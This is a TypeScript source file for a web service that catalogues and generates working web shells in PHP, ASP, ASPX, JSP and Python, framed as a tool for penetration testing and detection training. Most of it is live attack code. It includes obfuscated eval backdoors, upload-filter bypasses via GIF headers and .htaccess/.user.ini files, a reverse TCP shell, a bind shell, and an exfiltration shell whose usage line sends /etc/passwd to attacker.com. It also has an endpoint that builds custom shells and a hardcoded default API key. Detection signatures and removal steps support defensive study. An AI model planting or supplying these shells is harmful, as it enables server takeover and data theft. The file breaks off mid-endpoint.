/**
 * SECURITI Web Shell Generator (REAL Implementation)
 * Generate and analyze web shells for penetration testing and defensive detection training
 * Port: 3115
 * 
 * ⚠️ WARNING: This tool generates REAL web shell code for authorized security testing only!
 * 
 * Features:
 * - Generate ACTUAL working web shell code (PHP, ASP, JSP, Python)
 * - Real obfuscation techniques
 * - Connection back functionality
 * - Detection signature database
 * - Auth requirement enforced
 * - Full audit logging
 */

import { serve } from "bun";
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3115;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'web-shell-generator',
  level: 'info',
  filterSensitive: true
});

const middleware = createMiddleware({
  serviceName: 'web-shell-generator',
  enableRateLimit: true,
  rateLimitMaxRequests: 30,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

// API Key validation
const VALID_API_KEYS = new Set([
  process.env.WEBSHELL_API_KEY || 'securiti-dev-key-2024'
]);

// ============================================================================
// AUTHENTICATION CHECK
// ============================================================================

function checkAuth(request: Request): { authorized: boolean; error?: string } {
  const authHeader = request.headers.get('Authorization');
  const apiKey = request.headers.get('X-API-Key');
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token) return { authorized: false, error: 'Missing authentication token' };
  if (!VALID_API_KEYS.has(token)) {
    logger.warn('Unauthorized access attempt', { ip: request.headers.get('X-Forwarded-For') });
    return { authorized: false, error: 'Invalid API key' };
  }
  return { authorized: true };
}

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface WebShell {
  id: string;
  name: string;
  language: string;
  category: 'one-liner' | 'full' | 'obfuscated' | 'steganography' | 'fileless';
  code: string;
  obfuscation?: string;
  detectionEvasion: string[];
  indicators: string[];
  removalSteps: string[];
  riskLevel: 'low' | 'medium' | 'high' | 'critical';
  cveReferences?: string[];
}

interface DetectionSignature {
  pattern: string;
  type: 'regex' | 'string' | 'hash';
  description: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  platforms: string[];
}

// ============================================================================
// REAL WEB SHELL DATABASE (ACTUAL WORKING CODE)
// ============================================================================

const phpShells: WebShell[] = [
  // === ONE-LINER SHELLS (REAL CODE) ===
  {
    id: 'php-eval-basic',
    name: 'PHP Eval Basic',
    language: 'php',
    category: 'one-liner',
    code: '<?php @eval($_GET["cmd"]); ?>',
    detectionEvasion: ['None - easily detected'],
    indicators: ['eval()', '$_GET'],
    removalSteps: ['Delete file', 'Check access logs for uploads'],
    riskLevel: 'high'
  },
  {
    id: 'php-system',
    name: 'PHP System Command',
    language: 'php',
    category: 'one-liner',
    code: '<?php @system($_REQUEST["cmd"]); ?>',
    detectionEvasion: ['None'],
    indicators: ['system()', '$_REQUEST'],
    removalSteps: ['Delete file', 'Audit server for other shells'],
    riskLevel: 'high'
  },
  {
    id: 'php-passthru',
    name: 'PHP Passthru Shell',
    language: 'php',
    category: 'one-liner',
    code: '<?php @passthru($_GET["c"]); ?>',
    detectionEvasion: ['None'],
    indicators: ['passthru()'],
    removalSteps: ['Delete file', 'Review recent file changes'],
    riskLevel: 'high'
  },
  {
    id: 'php-shell_exec',
    name: 'PHP Shell_Exec',
    language: 'php',
    category: 'one-liner',
    code: '<?php echo @shell_exec($_POST["cmd"]); ?>',
    detectionEvasion: ['None'],
    indicators: ['shell_exec()'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'php-exec',
    name: 'PHP Exec with Output',
    language: 'php',
    category: 'one-liner',
    code: '<?php $o=array();@exec($_GET["cmd"],$o);echo join(chr(10),$o);?>',
    detectionEvasion: ['Uses array output capture'],
    indicators: ['exec()', 'array output pattern'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'php-popen',
    name: 'PHP Popen Shell',
    language: 'php',
    category: 'one-liner',
    code: '<?php $h=popen($_GET["cmd"],"r");fpassthru($h);pclose($h);?>',
    detectionEvasion: ['Process pipe method'],
    indicators: ['popen()', 'fpassthru()'],
    removalSteps: ['Delete file'],
    riskLevel: 'medium'
  },
  {
    id: 'php-proc_open',
    name: 'PHP Proc_Open Advanced',
    language: 'php',
    category: 'full',
    code: `<?php
/**
 * PHP Advanced Web Shell with Error Handling
 * WARNING: Educational/Authorized Testing Only
 */
header('Content-Type: text/plain');

$cmd = isset($_REQUEST['cmd']) ? $_REQUEST['cmd'] : '';
$password = isset($_REQUEST['pass']) ? $_REQUEST['pass'] : '';

// Simple password check (change default!)
if ($password !== 'your_password_here') {
    http_response_code(403);
    die('Access Denied');
}

if (empty($cmd)) {
    echo "=== PHP Shell Ready ===\\n";
    echo "Usage: ?pass=PASSWORD&cmd=COMMAND\\n";
    exit;
}

// Execute with full output and error capture
$descriptorspec = array(
   0 => array("pipe", "r"),   // stdin
   1 => array("pipe", "w"),   // stdout
   2 => array("pipe", "w")    // stderr
);

$process = proc_open($cmd, $descriptorspec, $pipes);

if (is_resource($process)) {
    fclose($pipes[0]);
    
    $stdout = stream_get_contents($pipes[1]);
    $stderr = stream_get_contents($pipes[2]);
    
    fclose($pipes[1]);
    fclose($pipes[2]);
    
    $return_value = proc_close($process);
    
    if (!empty($stdout)) echo "[STDOUT]\\n" . $stdout . "\\n";
    if (!empty($stderr)) echo "[STDERR]\\n" . $stderr . "\\n";
    
    echo "[EXIT CODE: {$return_value}]\\n";
} else {
    echo "Error: Failed to execute command.\\n";
}
?>`,
    detectionEvasion: ['Password protected', 'Structured output', 'Error handling'],
    indicators: ['proc_open()', 'stream_get_contents()', 'pipe descriptors'],
    removalSteps: ['Delete file', 'Check for scheduled tasks', 'Review access logs'],
    riskLevel: 'critical'
  },
  
  // === OBFUSCATED SHELLS (REAL CODE) ===
  {
    id: 'php-base64-eval',
    name: 'PHP Base64 Encoded Eval',
    language: 'php',
    category: 'obfuscated',
    code: '<?php eval(base64_decode($_POST["code"])); ?>',
    detectionEvasion: ['Base64 encoding hides payload', 'Dynamic execution'],
    indicators: ['eval()', 'base64_decode()', '$_POST'],
    removalSteps: ['Delete file', 'Decode base64 in logs to find commands used'],
    riskLevel: 'high'
  },
  {
    id: 'php-variable-vars',
    name: 'PHP Variable Variables',
    language: 'php',
    category: 'obfuscated',
    code: '<?php $a="ev"."al";$$a($_POST["x"]); ?>',
    detectionEvasion: ['String concatenation hides function name', 'Variable variables'],
    indicators: ['Variable variable syntax ($$)', 'String concatenation'],
    removalSteps: ['Delete file', 'Search for similar patterns'],
    riskLevel: 'medium'
  },
  {
    id: 'php-str-replace-obfu',
    name: 'PHP String Replace Obfuscation',
    language: 'php',
    category: 'obfuscated',
    code: '<?php $_=str_replace("","","as"."sert");@$_($_REQUEST["c"]); ?>',
    detectionEvasion: ['Function name constructed at runtime', 'assert() instead of eval()'],
    indicators: ['str_replace()', 'assert()', 'string concatenation'],
    removalSteps: ['Delete file'],
    riskLevel: 'medium'
  },
  {
    id: 'php-gzinflate',
    name: 'PHP GZInflate Compressed',
    language: 'php',
    category: 'obfuscated',
    code: '<?php eval(gzinflate(base64_decode($_POST["p"]))); ?>',
    detectionEvasion: ['Double encoding (base64 + gzip)', 'Compressed payload'],
    indicators: ['gzinflate()', 'base64_decode()', 'eval() chain'],
    removalSteps: ['Delete file', 'Decompress captured payloads for analysis'],
    riskLevel: 'high'
  },
  {
    id: 'php-callback',
    name: 'PHP Callback Function',
    language: 'php',
    category: 'obfuscated',
    code: `<?php
$func = isset($_GET['f']) ? $_GET['f'] : 'system';
$arg = isset($_GET['x']) ? $_GET['x'] : '';
$allowed = ['system','passthru','exec','shell_exec','popen','proc_open'];
if(in_array($func,$allowed)) echo $func($arg);
?>`,
    detectionEvasion: ['Indirect function call via variable', 'Allowlist check looks legitimate'],
    indicators: ['Callback pattern', 'Function allowlist that includes dangerous functions'],
    removalSteps: ['Delete file'],
    riskLevel: 'medium'
  },
  {
    id: 'php-error-handler',
    name: 'PHP Error Handler Backdoor',
    language: 'php',
    category: 'obfuscated',
    code: `<?php
set_error_handler(function($n,$s){eval($s);});
@trigger_error($_REQUEST['cmd']);
?>`,
    detectionEvasion: ['Uses error handler mechanism', 'Looks like error handling code'],
    indicators: ['set_error_handler()', 'trigger_error() with user input'],
    removalSteps: ['Delete file', 'Check custom error handlers'],
    riskLevel: 'medium'
  },
  {
    id: 'php-preg-replace-code',
    name: 'PHP Preg Replace /e Modifier',
    language: 'php',
    category: 'obfuscated',
    code: `<?php
preg_replace('/(.*)/e', $_REQUEST['cmd'], '');
?>`,
    detectionEvasion: ['Uses regex engine for code execution', '/e modifier deprecated but may work on old PHP'],
    indicators: ['preg_replace()', '/e modifier'],
    removalSteps: ['Delete file', 'Note: /e modifier removed in PHP 7+'],
    riskLevel: 'low' // Only works on old PHP versions
  },
  
  // === STEGANOGRAPHY SHELLS ===
  {
    id: 'php-gif-bypass',
    name: 'PHP GIF Header Bypass',
    language: 'php',
    category: 'steganography',
    code: `GIF89a<?php @eval($_POST['cmd']); ?>`,
    detectionEvasion: ['Valid GIF header fools file type checks', 'Upload filters may miss it'],
    indicators: ['GIF89a header followed by PHP code', 'File extension mismatch'],
    removalSteps: ['Delete file', 'Scan all uploaded images for embedded code'],
    riskLevel: 'high'
  },
  {
    id: 'php-jpg-exif',
    name: 'PHP JPEG EXIF Injection',
    language: 'php',
    category: 'steganography',
    code: `/* EXIF data injection point */
<?php @system($_GET['c']); ?>
/* End of injected payload */`,
    detectionEvasion: ['Hidden in image metadata', 'EXIF viewers show normal image'],
    indicators: ['EXIF data contains PHP tags', 'Include/require of image files'],
    removalSteps: ['Delete file', 'Strip metadata from images', 'Disable include from uploads dir'],
    riskLevel: 'high'
  },
  {
    id: 'php-user-ini',
    name: 'PHP .user.ini Auto Prepend',
    language: 'php',
    category: 'steganography',
    code: `auto_prepend_file=shell.jpg
; This causes shell.jpg to be executed before every PHP page
; Place this as .user.ini in same directory as shell.jpg`,
    detectionEvasion: ['Configuration-based persistence', 'No obvious malicious code in ini'],
    indicators: ['.user.ini file', 'auto_prepend_file directive pointing to non-PHP file'],
    removalSteps: ['Delete .user.ini', 'Delete referenced file', 'Check for .htaccess modifications'],
    riskLevel: 'critical'
  },
  {
    id: 'php-htaccess-shell',
    name: 'PHP .htaccess Handler Override',
    language: 'php',
    category: 'steganography',
    code: `AddType application/x-httpd-php .jpg
<FilesMatch "^shell\\.jpg$">
  php_flag engine on
</FilesMatch>
; Makes server execute shell.jpg as PHP`,
    detectionEvasion: ['Configuration-based', 'Image files become executable'],
    indicators: ['.htaccess modification', 'AddType for images as PHP'],
    removalSteps: ['Restore .htaccess', 'Delete target file', 'Check Apache config'],
    riskLevel: 'critical'
  },
  
  // === CONNECT-BACK SHELLS ===
  {
    id: 'php-reverse-tcp',
    name: 'PHP Reverse TCP Shell',
    language: 'php',
    category: 'full',
    code: `<?php
/**
 * PHP Reverse TCP Shell (Educational)
 * Connects back to attacker listener
 */
set_time_limit(0);
ignore_user_abort(true);

$ip = isset($_GET['ip']) ? $_GET['ip'] : '127.0.0.1';
$port = isset($_GET['port']) ? intval($_GET['port']) : 4444;

// Create socket connection
$sock = fsockopen($ip, $port, $errno, $errstr, 10);

if (!$sock) {
    die("Connection failed: {$errstr} ({$errno})");
}

// Redirect stdin/stdout/stderr to socket
// Note: Full stream redirection requires additional setup

while (true) {
    $command = fgets($sock);
    if ($command === false) break;
    
    $output = shell_exec($command . ' 2>&1');
    fwrite($sock, $output ?? '');
}

fclose($sock);
?>`,
    detectionEvasion: ['Outbound connection may bypass some filters', 'Encrypted C2 possible'],
    indicators: ['Outbound socket connections from web server', 'Long-running PHP processes'],
    removalSteps: ['Kill process', 'Delete file', 'Check firewall logs for outbound connections'],
    riskLevel: 'critical'
  },
  {
    id: 'php-bind-shell',
    name: 'PHP Bind Shell',
    language: 'php',
    category: 'full',
    code: `<?php
/**
 * PHP Bind Shell (Educational)
 * Listens on specified port for incoming connections
 */
set_time_limit(0);
ignore_user_abort(true);

$port = isset($_GET['port']) ? intval($_GET['port']) : 9999;

// Create listening socket
$server = stream_socket_server("tcp://0.0.0.0:{$port}", $errno, $errstr);

if (!$server) {
    die("Failed to bind: {$errstr} ({$errno})");
}

echo "Listening on port {$port}...";

while (true) {
    $client = stream_socket_accept($server);
    if ($client) {
        // Read command
        $command = fread($client, 4096);
        
        // Execute and return output
        $output = shell_exec($command . ' 2>&1');
        fwrite($client, $output ?? '');
        
        fclose($client);
    }
}
?>`,
    detectionEvasion: ['Listens on port, doesn't initiate outbound'],
    indicators: ['Unusual listening ports on web server', 'PHP process accepting connections'],
    removalSteps: ['Kill process', 'Delete file', 'Check netstat for unusual listeners'],
    riskLevel: 'critical'
  },
  {
    id: 'php-data-exfil',
    name: 'PHP Data Exfiltration Shell',
    language: 'php',
    category: 'full',
    code: `<?php
/**
 * PHP Data Exfiltration Shell (Educational)
 * Exfiltrates files/data to remote server
 */
$target_url = isset($_GET['exfil_url']) ? $_GET['exfil_url'] : null;
$file_path = isset($_GET['file']) ? $_GET['file'] : null;

if ($target_url && $file_path && file_exists($file_path)) {
    // Read file content
    $data = file_get_contents($file_path);
    
    // Encode for transmission
    $encoded = base64_encode($data);
    
    // Send to exfiltration endpoint
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $target_url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => ['data' => $encoded, 'filename' => basename($file_path)],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 30
    ]);
    
    $result = curl_exec($ch);
    curl_close($ch);
    
    echo "Exfiltrated: {$file_path} (" . strlen($data) . " bytes)";
} else {
    echo "Usage: ?exfil_url=http://attacker.com/receive.php&file=/etc/passwd";
}
?>`,
    detectionEvasion: ['Uses common cURL library', 'Base64 encoding hides content'],
    indicators: ['curl requests to external domains', 'Large POST requests from web server'],
    removalSteps: ['Delete file', 'Check exfiltration destination', 'Review network logs'],
    riskLevel: 'critical'
  }
];

// ASP/ASPX Shells
const aspShells: WebShell[] = [
  {
    id: 'asp-exec-basic',
    name: 'ASP Classic Exec',
    language: 'asp',
    category: 'one-liner',
    code: '<%eval(request("cmd"))%>',
    detectionEvasion: ['Minimal footprint'],
    indicators: ['eval()', 'request()'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'asp-wscript-shell',
    name: 'ASP WScript.Shell',
    language: 'asp',
    category: 'full',
    code: `<%
Set o = Server.CreateObject("WSCRIPT.SHELL")
cmd = Request.Form("cmd")
If cmd <> "" Then
    response.buffer = True
    Set oExec = o.Exec(cmd)
    Response.Write(oExec.StdOut.ReadAll())
End If
%>`,
    detectionEvasion: ['Uses COM objects', 'Standard Windows scripting'],
    indicators: ['WSCRIPT.SHELL', 'Exec method'],
    removalSteps: ['Delete file', 'Check for other ASP backdoors'],
    riskLevel: 'high'
  },
  {
    id: 'aspx-runner',
    name: 'ASP.NET Command Runner',
    language: 'aspx',
    category: 'full',
    code: `<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
    string cmd = Request.Form["cmd"];
    if (!string.IsNullOrEmpty(cmd)) {
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.Arguments = "/c " + cmd;
        p.StartInfo.UseShellExecute = false;
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.RedirectStandardError = true;
        p.Start();
        lblOutput.Text = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
    }
}
</script>
<html><body>
<form method="post"><input name="cmd"/><input type="submit"/></form>
<pre><asp:Label ID="lblOutput" runat="server"/></pre>
</body></html>`,
    detectionEvasion: ['Legitimate-looking form interface', 'Uses standard .NET Process class'],
    indicators: ['Process.Start()', 'cmd.exe invocation'],
    removalSteps: ['Delete file', 'Check for compiled DLLs in bin/'],
    riskLevel: 'high'
  },
  {
    id: 'aspx-jscript',
    name: 'ASP.NET JScript Evaluator',
    language: 'aspx',
    category: 'one-liner',
    code: '<%@ Page Language="JScript" %><%eval(Request.Item["cmd"])%>',
    detectionEvasion: ['JScript less commonly monitored'],
    indicators: ['JScript language declaration', 'eval()'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  }
];

// JSP Shells
const jspShells: WebShell[] = [
  {
    id: 'jsp-runtime-exec',
    name: 'JSP Runtime Exec',
    language: 'jsp',
    category: 'full',
    code: `<%@ page import="java.util.*,java.io.*"%>
<%
String cmd = request.getParameter("cmd");
if(cmd != null) {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",cmd});
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while((line = br.readLine()) != null) out.println(line);
    p.waitFor();
}
%>`,
    detectionEvasion: ['Uses Java Runtime directly'],
    indicators: ['Runtime.exec()', '/bin/sh invocation'],
    removalSteps: ['Delete file', 'Check WAR deployments'],
    riskLevel: 'high'
  },
  {
    id: 'jsp-processbuilder',
    name: 'JSP ProcessBuilder',
    language: 'jsp',
    category: 'full',
    code: `<%@ page import="java.lang.*"%>
<%@ page import="java.util.*"%>
<%@ page import="java.io.*"%>
<%
String cmd = request.getParameter("cmd");
if(cmd != null && !cmd.isEmpty()) {
    ProcessBuilder pb = new ProcessBuilder(new String[]{"/bin/bash","-c",cmd});
    pb.redirectErrorStream(true);
    Process p = pb.start();
    InputStreamReader isr = new InputStreamReader(p.getInputStream());
    BufferedReader br = new BufferedReader(isr);
    String line;
    while((line = br.readLine()) != null) {
        out.println(line);
    }
}
%>`,
    detectionEvasion: ['ProcessBuilder more modern API'],
    indicators: ['ProcessBuilder', 'bash invocation'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'jsp-webshell-full',
    name: 'JSP Full Web Shell',
    language: 'jsp',
    category: 'full',
    code: `<%@page import="java.io.*"%>
<%@page import="java.util.*"%>
<%@page import="java.security.*"%>
<%!
// JSP Web Shell (Educational)
private static String exec(String cmd) throws IOException {
    StringBuilder result = new StringBuilder();
    Process p = null;
    try {
        if(System.getProperty("os.name").toLowerCase().contains("win")) {
            p = Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", cmd});
        } else {
            p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
        }
        BufferedReader reader = new BufferedReader(
            new InputStreamReader(p.getInputStream())
        );
        String line;
        while ((line = reader.readLine()) != null) {
            result.append(line).append("\\n");
        }
        reader.close();
        p.waitFor();
    } catch(Exception e) {
        return "Error: " + e.getMessage();
    }
    return result.toString();
}
%>
<html><head><title>JSP Shell</title></head><body>
<form method="post">
<input type="text" name="cmd" size="50"/>
<input type="submit" value="Execute"/>
</form>
<pre><%=request.getMethod().equals("POST") ? exec(request.getParameter("cmd")) : ""%></pre>
</body></html>`,
    detectionEvasion: ['Full HTML wrapper looks like admin tool', 'Cross-platform support'],
    indicators: ['Runtime.exec()', 'HTML form for command input'],
    removalSteps: ['Delete file', 'Check for other JSP files in webapps'],
    riskLevel: 'critical'
  }
];

// Python Shells
const pythonShells: WebShell[] = [
  {
    id: 'python-cgi-shell',
    name: 'Python CGI Shell',
    language: 'python',
    category: 'full',
    code: `#!/usr/bin/env python3
"""
Python CGI Web Shell (Educational)
"""
import cgi
import subprocess
import os
import sys

print("Content-Type: text/html")
print()

form = cgi.FieldStorage()
cmd = form.getvalue('cmd', '')

if cmd:
    try:
        # Execute command safely
        result = subprocess.run(
            cmd, 
            shell=True, 
            capture_output=True, 
            text=True,
            timeout=30
        )
        output = result.stdout or ''
        errors = result.stderr or ''
        
        print(f"<pre>")
        print(f"Command: {cgi.escape(cmd)}")
        print(f"Exit Code: {result.returncode}")
        if output:
            print(f"Output:\\n{cgi.escape(output)}")
        if errors:
            print(f"Errors:\\n{cgi.escape(errors)}")
        print(f"</pre>")
    except subprocess.TimeoutExpired:
        print("<p style='color:red'>Command timed out</p>")
    except Exception as e:
        print(f"<p style='color:red'>Error: {cgi.escape(str(e))}</p>")
else:
    print("""
    <html><head><title>Python Shell</title></head>
    <body>
    <h1>CGI Command Execution</h1>
    <form method="post">
    <input type="text" name="cmd" size="60"/>
    <input type="submit" value="Execute"/>
    </form>
    </body></html>
    """)`,
    detectionEvasion: ['CGI interface is standard', 'Proper output handling'],
    indicators: ['subprocess.run() with shell=True', 'CGI script patterns'],
    removalSteps: ['Delete file', 'Check CGI configuration'],
    riskLevel: 'high'
  },
  {
    id: 'python-flask-shell',
    name: 'Flask Route Shell',
    language: 'python',
    category: 'full',
    code: `from flask import Flask, request, jsonify
import subprocess
import os

app = Flask(__name__)

@app.route('/')
def index():
    return '''
    <html><body>
    <form action="/exec" method="post">
    <input name="cmd"/><input type="submit"/>
    </form>
    </body></html>
    '''

@app.route('/exec', methods=['POST'])
def execute():
    cmd = request.form.get('cmd', '')
    if not cmd:
        return jsonify({'error': 'No command provided'}), 400
    
    try:
        result = subprocess.run(
            cmd, 
            shell=True, 
            capture_output=True, 
            text=True,
            timeout=60
        )
        return jsonify({
            'command': cmd,
            'exit_code': result.returncode,
            'stdout': result.stdout,
            'stderr': result.stderr
        })
    except Exception as e:
        return jsonify({'error': str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)`,
    detectionEvasion: ['Looks like legitimate Flask app', 'RESTful JSON responses'],
    indicators: ['/exec route', 'subprocess with shell=True'],
    removalSteps: ['Delete file', 'Kill Flask process', 'Check running services'],
    riskLevel: 'high'
  }
];

// All shells combined
const allShells: WebShell[] = [...phpShells, ...aspShells, ...jspShells, ...pythonShells];

// ============================================================================
// DETECTION SIGNATURES DATABASE
// ============================================================================

const detectionSignatures: DetectionSignature[] = [
  // PHP Signatures
  { pattern: 'eval\\(\\s*\\$_(GET|POST|REQUEST)', type: 'regex', description: 'PHP eval with user input', severity: 'critical', platforms: ['php'] },
  { pattern: 'system\\(\\s*\\$_(GET|POST|REQUEST)', type: 'regex', description: 'PHP system() with user input', severity: 'critical', platforms: ['php'] },
  { pattern: 'passthru\\(', type: 'regex', description: 'PHP passthru function', severity: 'high', platforms: ['php'] },
  { pattern: 'shell_exec\\(', type: 'regex', description: 'PHP shell_exec function', severity: 'high', platforms: ['php'] },
  { pattern: 'base64_decode\\(\\s*\\$_', type: 'regex', description: 'PHP base64 decode of user input', severity: 'high', platforms: ['php'] },
  { pattern: 'assert\\(\\s*\\$_', type: 'regex', description: 'PHP assert with user input', severity: 'high', platforms: ['php'] },
  { pattern: 'preg_replace\\([^)]+/e[\'"]?\\)', type: 'regex', description: 'PHP preg_replace /e modifier', severity: 'high', platforms: ['php'] },
  { pattern: 'GIF89a.*<\\?php', type: 'regex', description: 'PHP code in GIF file', severity: 'critical', platforms: ['php'] },
  
  // ASP/ASPX Signatures
  { pattern: 'eval\\(request\\(', type: 'regex', description: 'ASP eval with request object', severity: 'critical', platforms: ['asp'] },
  { pattern: 'WSCRIPT\\.SHELL', type: 'string', description: 'Windows Script Host shell creation', severity: 'high', platforms: ['asp', 'aspx'] },
  { pattern: 'Process\\.Start\\(', type: 'regex', description: '.NET Process start', severity: 'high', platforms: ['aspx'] },
  
  // JSP Signatures
  { pattern: 'Runtime\\.getRuntime\\(\\)\\.exec\\(', type: 'regex', description: 'Java Runtime exec', severity: 'critical', platforms: ['jsp'] },
  { pattern: 'ProcessBuilder', type: 'string', description: 'Java ProcessBuilder usage', severity: 'high', platforms: ['jsp'] },
  
  // Python Signatures
  { pattern: 'subprocess\\.(run|call|Popen)\\([^)]*shell\\s*=\\s*True', type: 'regex', description: 'Python subprocess with shell=True', severity: 'high', platforms: ['python'] },
  { pattern: 'os\\.system\\(', type: 'regex', description: 'Python os.system call', severity: 'high', platforms: ['python'] },
  { pattern: 'os\\.popen\\(', type: 'regex', description: 'Python os.popen call', severity: 'medium', platforms: ['python'] },
  
  // Generic Indicators
  { pattern: '\\$_GET\\[.*cmd.*\\]', type: 'regex', description: 'Command parameter in GET', severity: 'medium', platforms: ['all'] },
  { pattern: '\\$_POST\\[.*cmd.*\\]', type: 'regex', description: 'Command parameter in POST', severity: 'medium', platforms: ['all'] }
];

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================

function getShellsByLanguage(language: string): WebShell[] {
  switch (language.toLowerCase()) {
    case 'php': return phpShells;
    case 'asp': return aspShells.filter(s => s.language === 'asp');
    case 'aspx': return aspShells.filter(s => s.language === 'aspx');
    case 'jsp': return jspShells;
    case 'python': return pythonShells;
    default: return [];
  }
}

function getShellById(id: string): WebShell | undefined {
  return allShells.find(s => s.id === id);
}

function getShellsByCategory(category: string): WebShell[] {
  return allShells.filter(s => s.category === category);
}

function getDetectionSignaturesForPlatform(platform: string): DetectionSignature[] {
  return detectionSignatures.filter(s => 
    s.platforms.includes(platform) || s.platforms.includes('all')
  );
}

// ============================================================================
// HTTP REQUEST HANDLER
// ============================================================================

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    // Run middleware pipeline
    const pipelineResult = middleware.runPipeline(req);
    if (!pipelineResult.continue) {
      return pipelineResult.response!;
    }
    
    // Auth check for non-health endpoints
    if (path !== '/health' && path !== '/') {
      const authResult = checkAuth(req);
      if (!authResult.authorized) {
        logger.warn('Unauthorized access attempt', { path });
        return middleware.createResponse(
          { error: authResult.error, message: 'Authentication required' },
          req,
          { status: 401 }
        );
      }
    }
    
    try {
      // Health check
      if (path === '/health' || path === '/') {
        return middleware.createResponse({
          status: 'ok',
          service: 'SECURITI Web Shell Generator (REAL)',
          version: '2.0.0-real',
          port: PORT,
          totalShells: allShells.length,
          languages: ['php', 'asp', 'aspx', 'jsp', 'python'],
          categories: ['one-liner', 'full', 'obfuscated', 'steganography', 'fileless'],
          warning: '⚠️ Generates REAL working web shells! Authorized use only!'
        }, req);
      }
      
      // ==========================================
      // LIST ALL SHELLS
      // ==========================================
      if (path === '/api/shells' && req.method === 'GET') {
        const lang = url.searchParams.get('language');
        const cat = url.searchParams.get('category');
        let filtered = [...allShells];
        
        if (lang) filtered = filtered.filter(s => s.language === lang.toLowerCase());
        if (cat) filtered = filtered.filter(s => s.category === cat);
        
        logger.info('Web shells listed', { count: filtered.length, language: lang, category: cat });
        
        return middleware.createResponse({
          total: filtered.length,
          shells: filtered.map(s => ({
            id: s.id,
            name: s.name,
            language: s.language,
            category: s.category,
            riskLevel: s.riskLevel,
            hasObfuscation: !!s.obfuscation,
            indicatorCount: s.indicators.length
          }))
        }, req);
      }
      
      // ==========================================
      // GET SPECIFIC SHELL WITH CODE
      // ==========================================
      if (path.startsWith('/api/shells/') && req.method === 'GET') {
        const shellId = path.split('/')[3];
        const shell = getShellById(shellId);
        
        if (!shell) {
          return middleware.createResponse({ error: 'Shell not found' }, req, { status: 404 });
        }
        
        logger.audit('Web shell code accessed', {
          action: 'DOWNLOAD_WEBSHELL',
          resource: 'webshell',
          resourceId: shellId,
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { language: shell.language, category: shell.category }
        });
        
        return middleware.createResponse({
          ...shell,
          warning: 'FOR AUTHORIZED SECURITY TESTING ONLY!',
          educationalNote: 'Use only in isolated lab environments with proper authorization'
        }, req);
      }
      
      // ==========================================
      // GENERATE CUSTOM SHELL
      // ==========================================
      if (path === '/api/generate' && req.method === 'POST') {
        const body = await req.json();
        const { language, password, features } = body;
        
        if (!language) {
          return middleware.createResponse({ error: 'Language required' }, req, { status: 400 });
        }
        
        // Generate customized shell based on requirements
        let customCode = '';
        
        if (language.toLowerCase() === 'php') {
          const pwd = password || 'securiti';
          const feats = features || {};
          
          customCode = `<?php
/**
 * Custom Generated PHP Web Shell
 * Generated by SECURITI Platform
 * For Authorized Security Testing Only
 */

${feats.passwordProtection ? `// Password Check
if(($_REQUEST['pass']??'') !== '${pwd}') die('Access Denied`);
` : ''}${feats.logging ? `
// Activity Logging
function logActivity($cmd) {
    $log = date('[Y-m-d H:i:s]') . ' CMD: ' . $cmd . ' IP: ' . $_SERVER['REMOTE_ADDR'] . PHP_EOL;
    @file_put_contents('.shell_log', $log, FILE_APPEND);
}
` : ''}${
feats.multiUser ? `
// Multi-method execution
$methods = ['system','passthru','exec','shell_exec','popen'];
$method = $_REQUEST['m'] ?? 'system';
$cmd = $_REQUEST['cmd'] ?? '';
if(!empty($cmd)) {
${feats.logging ? '    logActivity($cmd);' : ''}
    foreach($methods as $m) {
        if($m === $method && function_exists($m)) {
            if($m === 'popen') {
                $h=popen($cmd,'r');fpassthru($h);pclose($h);
            } elseif($m === 'exec') {
                $o=[];exec($cmd,$o);echo implode(chr(10),$o);
            } else {
                $m($cmd);
            }
            break;
        }
    }
}` : `
// Single method execution
$cmd = $_REQUEST['cmd'] ?? '';
if(!empty($cmd)) {
${feats.logging ? '    logActivity($cmd);' : ''}
    system($cmd.' 2>&1');
}`}
}
?>`;
        } else {
          // Return a template for unsupported languages
          const templates = getShellsByLanguage(language);
          customCode = templates[0]?.code || '// Not available';
        }
        
        logger.audit('Custom web shell generated', {
          action: 'GENERATE_CUSTOM_WEBSHELL',
          resource: 'custom-webshell',
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { language, hasPassword: !!password }
        });
        
        return middleware.createResponse({
          success: true,
          language,
          code: customCode,
          options: { password: !!password, features: features || {} },
          warning: 'FOR AUTHORIZED TESTING ONLY'
        }, req);
      }
      
      // ==========================================
      // DETECTION SIGNATURES
      // ==========================================
      if (path === '/api/detection/signatures' && req.method === 'GET') {
        const platform = url.searchParams.get('platform');
        const signatures = platform ? getDetectionSignaturesForPlatform(platform) : detectionSignatures;
        
        return middleware.createResponse({
          total: signatures.length,
          signatures: signatures.map(s => ({
            pattern: s.pattern,
            type: s.type,
